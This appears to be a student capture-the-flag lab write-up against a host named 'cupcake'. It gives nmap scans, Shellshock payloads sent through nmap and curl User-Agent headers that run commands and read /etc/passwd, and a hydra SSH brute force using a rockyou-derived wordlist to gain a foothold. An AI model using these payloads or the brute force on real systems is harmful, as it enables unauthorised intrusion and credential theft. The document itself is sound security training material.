## Part 1 - Active Recon
For Active Recon, we are first going to do a scan of the top 100 ports from the host using this command:

`sudo nmap 10.0.5.23 --top-ports 100`

![image](https://github.com/seabar24/SEC-335/assets/71162295/2342574f-b804-4bcd-bcc8-898cbfab4c88)

We see that there are two open ports from cupcake and we will be using these to scan for more verbose information on cupcake knowing they are open. Use the following command:

`sudo nmap 10.0.5.23 -p 22,83 -A`

From this scan, we were able to see the services running on those ports, the versions and OS of cupcake, as well as the kernel being used.

## Part 2 Dealing with Targets and Scans

Next, we are going to make a way to export the nmap scans into a more readable format. First install the following:

### Installing nmaptocsv
```
sudo apt update
sudo apt install python3-pip
sudo pip install nmaptocsv
```    
### Exporting Nmap Scan
This demo video explains how to export the nmap scan into a Google Sheets file. This will make the information from the scan more readable.

- [Demo Video](https://drive.google.com/file/d/1KbtF767jcQyxHQ86xMZLfo7HRqTY8898/view)

## Part 4 Remote Code Execution Vulnerability
> THESE COMMANDS WERE DONE IN A LAB ENVIRONMENT AND SHOULD NOT BE DONE IN A REAL WORLD SETTING UNLESS EXPRESS PERMISSION IS GIVEN.

For executing remote code, we are going to use [shellshock](https://owasp.org/www-pdf-archive/Shellshock_-_Tudor_Enache.pdf) which uses a vulnerability within Bash that, "executes trailing commands when importing a function definition into an environmental variable."

This will do a `whoami` command from the cupcake server:

```
sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /usr/bin/whoami" 10.0.5.23
```

This command will show off major and minor releases of kernel:

```
sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/uname -a" 10.0.5.23
``` 

![image](https://github.com/seabar24/SEC-335/assets/71162295/55693a73-caa9-4a8d-906c-409e27232e02)

This command will show off the OS release:
   
```
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/redhat-release' bash -s :'' http://10.0.5.23/cgi-bin/status
```  

![image](https://github.com/seabar24/SEC-335/assets/71162295/4cea6351-1dd7-46ce-8d58-497b0b328005)


This command will show off the contents of `/etc/passwd`:
```
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd-' bash -s :'' http://10.0.5.23/cgi-bin/status
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/96c2f0ba-b16a-4b6c-8073-5ae53fccd912)

This command will show off the the html contents of the page:
```
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /var/www/cgi-bin/status' bash -s :'' http://10.0.5.23/cgi-bin/status
```        

![image](https://github.com/seabar24/SEC-335/assets/71162295/fb51cc25-37e0-448c-becc-d8065e6fe0ea)

This command shows off a running ifconfig of cupcake:
```
curl -H 'User-Agent: () { :; }; echo ; echo ; /sbin/ifconfig' bash -s :'' http://10.0.5.23/cgi-bin/status
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/45c94fe0-c50f-466a-a224-87cdda7cfb41)

## Part 5 - The Foothold

    We found a user in our /etc/passwd shell-schock named "samwise" and that who is we are going to target
    From here we want to use zcat command to make a list of possible passwords
        zcat /usr/share/wordlists/rockyou.txt.gz| grep -i samwise >> listofpasswords.txt
    Now we are ready for the brute attack using hyrda
        sudo hydra -l samwise -P listofpasswords.txt 10.0.5.23 -t 4 ssh
        If this worked you will see login and password of the target
    After this we have to install kali tweaks to be able to ssh into samwise system
        sudo apt-get kali tweaks
        Kali-tweaks -h
        from here you want to go to hardening
        Once in here you need to star SSH Client in the GUI
    Now we can ssh into the target system using login@hostname then type the password that we cracked.
    From here as part of the assignment to prove we were there we just had to cat user-flag.txt which proves we are in the system.

## Part 6 - Root Compromise
## cQuestions